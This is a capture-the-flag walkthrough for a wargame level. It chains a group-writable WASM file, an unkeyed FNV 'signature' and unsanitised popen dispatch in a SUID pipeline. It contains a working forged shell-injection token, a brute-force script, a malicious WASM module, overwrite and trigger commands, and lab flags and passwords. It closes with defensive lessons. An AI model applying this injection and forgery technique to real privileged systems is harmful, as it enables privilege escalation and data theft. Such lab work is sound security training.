Password to log in : s19q3m3u4toaequegh8ahpicel   (the level09 flag)
Target : read flag10's flag.

Summary (the chain):
  A SUID binary (enzo_runner, owned by flag10) runs a fixed pipeline AS flag10:
      wasmtime /opt/snowcrash/level10/enzo.wasm | qjs /opt/snowcrash/level10/validate.js
  - enzo.wasm prints a token "v1:<hash>:<fnv>" to stdout.
  - validate.js reads that token, checks it, and DISPATCHES it to a shell
    command via std.popen (QuickJS), selecting the command by the first two
    chars of the signature field.
  Two flaws combine:
  (1) enzo.wasm is GROUP-WRITABLE by level10  -> we control the token.
  (2) validate.js splices the (unsanitised) token field into a shell command,
      and its "signature" is just FNV-1a of that field (no secret) -> forgeable.
  So we overwrite enzo.wasm with a module that prints a FORGED token whose
  field contains a shell-injection payload. enzo_runner then runs it as flag10.


1. Recon
--------
id ; groups
ls -la /opt/snowcrash/level10/
    --> drwxr-xr-x root   root    .                 (dir: not writable by us)
        -r-sr-x--- flag10 level10 enzo_runner       (SUID flag10; we can execute)
        -rw-rw---- flag10 level10 enzo.wasm         (group level10 = rw -> WRITABLE)
        -rwxr-x--- flag10 level10 pipeline.sh       (group r-x, not writable)
        -rw-r----- flag10 level10 validate.js       (group r, not writable)
    --> Key: enzo.wasm is group-writable and we are in group level10.


2. Understand enzo.wasm  (decompile with wasm2wat)
--------------------------------------------------
wasm2wat enzo.wasm > enzo.wat ; less enzo.wat
    --> A WASI module (_start, fd_write, exported memory). It:
        - builds a hex table "0123456789abcdef" in memory,
        - computes a base-31 string hash (h = h*31 + c) of the literal
          "enzosecret"  -> 0x517fb5ce,
        - formats it as "00517fb5ce",
        - computes FNV-1a 32-bit of that string -> 0xfc1188f7,
        - writes "v1:00517fb5ce:fc1188f7\n" to stdout via fd_write.
    --> It also contains CRC-16 and Adler-32 helper funcs that are NEVER called
        (decoys). Running it prints:  v1:00517fb5ce:fc1188f7


3. Understand validate.js  (QuickJS)
------------------------------------
cat validate.js
    --> Reads one line (the token) from stdin: std.in.getline().
    --> Pipeline of checks:
          _normalize : trim, NFC, strip control/invisible chars
          _split     : must contain ':', split on ':'
          _validateL : must be EXACTLY 3 fields
          _validateV : field0 must be "v1"
          _checkReserved : field1 not in __proto__/constructor/prototype
          _verify    : field2 === FNV1a(field1) as 8 hex digits
          dispatch   : key = FNV1a("1" + field2[0:2]).toString(36)
                       picks a handler and runs:  popen(<prefix> + field1, 'r')
    --> Handlers (prefix chosen by first 2 chars of field2):
          "fc" -> "logger -t appd "     (_k0)
          "d0" -> "systemctl reload "    (_k1)
          "a4" -> "ping -c1 "            (_k2)
    --> FLAW: field1 goes UNSANITISED into std.popen (a shell). The schema's
        charset /^[a-f0-9:]+$/ is DEFINED but never applied. The "signature"
        is only FNV1a(field1) (no secret key) -> any token is forgeable.
    --> The default enzo token has field2 "fc1188f7" -> runs "logger -t appd 00517fb5ce".


4. Understand enzo_runner  (SUID)
---------------------------------
strings /opt/snowcrash/level10/enzo_runner
    --> Uses: setresuid/setresgid (-> flag10), setenv HOME=/home/flag10, pipe,
        fork, dup2, execl.
    --> HARDCODED absolute paths:
          /usr/local/bin/wasmtime   /opt/snowcrash/level10/enzo.wasm
          /usr/bin/qjs              /opt/snowcrash/level10/validate.js
    --> So enzo_runner IS the pipeline, in C, run as flag10. It IGNORES its own
        arguments (the paths are fixed). Absolute paths + execl (no shell) means
        no PATH hijack and no shell injection at this layer -> the injection
        must come through the token (step 3), via our writable enzo.wasm.


5. Why we overwrite in place (not mv)
-------------------------------------
mv enzo.wasm ~/     --> Permission denied
    --> The DIRECTORY /opt/snowcrash/level10 is root:root 755 (no write for us).
        mv/rm/rename modify the directory, so they fail. But WRITING a file's
        CONTENTS needs write on the FILE (we have group rw on enzo.wasm). So we
        overwrite in place with '>' or cat, never mv/rm.


6. Forge the token
------------------
We need a token  v1:<field1>:<field2>  where:
  - field1 = injection payload, starts with ';' (to break out of whatever
    prefix the handler prepends), contains NO ':' and no control chars,
  - field2 = FNV1a(field1) as 8 hex (so _verify passes),
  - field2 must start with fc / d0 / a4 (so a handler is selected).
We pad field1 with a trailing shell comment " #<nonce>" and brute-force the
nonce until the hash starts with one of those prefixes.

Python helper:
  def fnv1a(s):
      h=0x811c9dc5
      for c in s: h=((h^ord(c))*0x01000193)&0xffffffff
      return h
  base=";getflag>/tmp/f 2>&1;cat /home/flag10/.flag>>/tmp/f 2>&1;chmod 666 /tmp/f #"
  for n in range(200000):
      f1=base+str(n); hx=format(fnv1a(f1),'08x')
      if hx[:2] in ("fc","d0","a4"):
          print(n, f1, hx); break

  --> nonce 104:
      field1 = ;getflag>/tmp/f 2>&1;cat /home/flag10/.flag>>/tmp/f 2>&1;chmod 666 /tmp/f #104
      field2 = d0fe8fcd         (starts "d0" -> "systemctl reload " handler)
      TOKEN  = v1:;getflag>/tmp/f 2>&1;cat /home/flag10/.flag>>/tmp/f 2>&1;chmod 666 /tmp/f #104:d0fe8fcd

So validate.js will run, as flag10:
  /bin/sh -c "systemctl reload ;getflag>/tmp/f 2>&1;cat /home/flag10/.flag>>/tmp/f 2>&1;chmod 666 /tmp/f #104"


7. Build a WASM that prints the forged token
---------------------------------------------
evil.wat:
  (module
    (import "wasi_snapshot_preview1" "fd_write"
      (func $fd_write (param i32 i32 i32 i32) (result i32)))
    (memory (export "memory") 1)
    (data (i32.const 16)
      "v1:;getflag>/tmp/f 2>&1;cat /home/flag10/.flag>>/tmp/f 2>&1;chmod 666 /tmp/f #104:d0fe8fcd\n")
    (func (export "_start")
      (i32.store (i32.const 0) (i32.const 16))   ;; iovec.buf = 16
      (i32.store (i32.const 4) (i32.const 91))   ;; iovec.len = 91 bytes
      (call $fd_write (i32.const 1) (i32.const 0) (i32.const 1) (i32.const 8))
      drop))

cat > ~/evil.wat << 'WAT'   ... (the module above) ...   WAT
wasmtime ~/evil.wat
    --> v1:;getflag>/tmp/f 2>&1;cat /home/flag10/.flag>>/tmp/f 2>&1;chmod 666 /tmp/f #104:d0fe8fcd


8. Overwrite enzo.wasm in place
-------------------------------
wat2wasm ~/evil.wat -o ~/evil.wasm
cat ~/evil.wasm > /opt/snowcrash/level10/enzo.wasm
    --> (if wat2wasm is unavailable, try: cat ~/evil.wat > .../enzo.wasm — most
        wasmtime builds parse the text format too.)
cat /opt/snowcrash/level10/enzo.wasm
    --> you can see the forged token string embedded in the module -> payload in place.


9. Fire the SUID chain and read the flag
----------------------------------------
/opt/snowcrash/level10/enzo_runner
    --> Too few arguments.
    --> NOT an error from enzo_runner: it is "systemctl reload" (our handler,
        given no unit) complaining on stderr. It means the token PASSED
        validation, hit the systemctl handler, and the shell command ran as
        flag10. Our ';getflag...;cat...;chmod...' ran right after it.
    --> (Proof it is the handler: the default enzo.wasm routes to the "logger"
        handler and prints a different message.)

cat /tmp/f
    --> <flag10's getflag output / .flag contents>   (fill in your value)


The vulnerability
-----------------
Several mistakes chained together:
  1. enzo.wasm is group-writable by the unprivileged user, so the input to the
     privileged pipeline is attacker-controlled.
  2. validate.js uses FNV-1a(field1) as a "signature". FNV is an unkeyed hash,
     so anyone can compute a valid signature -> forgery. A signature must use a
     secret key (HMAC) or real crypto.
  3. validate.js builds a shell command by concatenating an unsanitised token
     field and runs it with std.popen -> command injection. The charset
     whitelist that would have blocked it was defined but never applied.
  4. enzo_runner runs the whole thing as flag10 (SUID), turning the injection
     into privileged code execution.

Lessons:
  - Never let a less-privileged user write inputs consumed by a privileged
    process (same root cause as level06/level08/level09).
  - Authentication/integrity needs a secret (HMAC), not a plain hash.
  - Never build shell commands by string concatenation of external input; and
    if you define a validation rule, actually apply it.

Flag : g457ws0du8osi4t4tlea00cxe